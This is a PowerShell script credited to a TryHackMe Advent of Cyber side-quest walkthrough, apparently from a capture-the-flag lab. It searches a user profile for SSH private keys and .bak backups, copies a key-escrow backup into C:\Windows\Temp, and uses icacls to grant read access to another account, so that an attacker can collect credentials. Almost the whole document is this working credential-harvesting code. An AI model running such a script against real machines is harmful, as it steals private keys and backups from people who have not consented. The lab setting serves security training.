# Fuente y referencia: RenatoCDM - https://github.com/RenatoCDM/guias-tryhackme-ptbr-publico/blob/d4f59f33b532da70f326b6af90a19226e2f4949d/series/advent-of-cyber/advent-of-cyber-2026-sidequest/side-quest-10-the-scaling-of-mt-ransummit.md?plain=1#L4
$ErrorActionPreference = 'Stop'
$profileRoot = 'C:\Users\blizzard.bear'
$statusPath = 'C:\Windows\Temp\sq10_escrow_status.txt'
$copyPath = 'C:\Windows\Temp\sq10_keyescrow_copy.bak'
$lines = New-Object System.Collections.Generic.List[string]
$lines.Add('IDENTITY=' + [Security.Principal.WindowsIdentity]::GetCurrent().Name)

try {
  $files = @(Get-ChildItem -LiteralPath $profileRoot -File -Force -Recurse -ErrorAction SilentlyContinue)
  $backups = @($files | Where-Object { $_.Extension -ieq '.bak' })
  $sshKeys = @($files | Where-Object { $_.Name -like 'id_*' -and $_.DirectoryName -match '\\[.]ssh($|\\)' })
  $lines.Add('BAK_COUNT=' + $backups.Count)
  foreach ($f in $backups) { $lines.Add('BAK=' + $f.FullName + '|BYTES=' + $f.Length) }
  $lines.Add('SSH_KEY_COUNT=' + $sshKeys.Count)
  foreach ($f in $sshKeys) { $lines.Add('SSH_KEY=' + $f.FullName) }

  $escrow = @($backups | Where-Object { $_.Name -match 'escrow' })
  if ($escrow.Count -eq 1) { $selected = $escrow[0] }
  elseif ($backups.Count -eq 1) { $selected = $backups[0] }
  else { $selected = $null }

  if ($null -ne $selected) {
    Copy-Item -LiteralPath $selected.FullName -Destination $copyPath -Force
    & icacls.exe $copyPath /grant 'RANSOMMIT\svc_sqlsummit:(R)' | Out-Null
    if ($LASTEXITCODE -ne 0) { throw ('icacls failed: ' + $LASTEXITCODE) }
    $lines.Add('COPIED=' + $selected.FullName)
    $lines.Add('COPY_PATH=' + $copyPath)
    $lines.Add('COPY_BYTES=' + (Get-Item -LiteralPath $copyPath).Length)
  }
  else { $lines.Add('COPY_SKIPPED=ambiguous_or_no_bak') }
}
catch {
  $lines.Add('ERROR=' + $_.Exception.Message)
}
finally {
  [IO.File]::WriteAllLines($statusPath, [string[]]$lines)
  & icacls.exe $statusPath /grant 'RANSOMMIT\svc_sqlsummit:(R)' | Out-Null
}
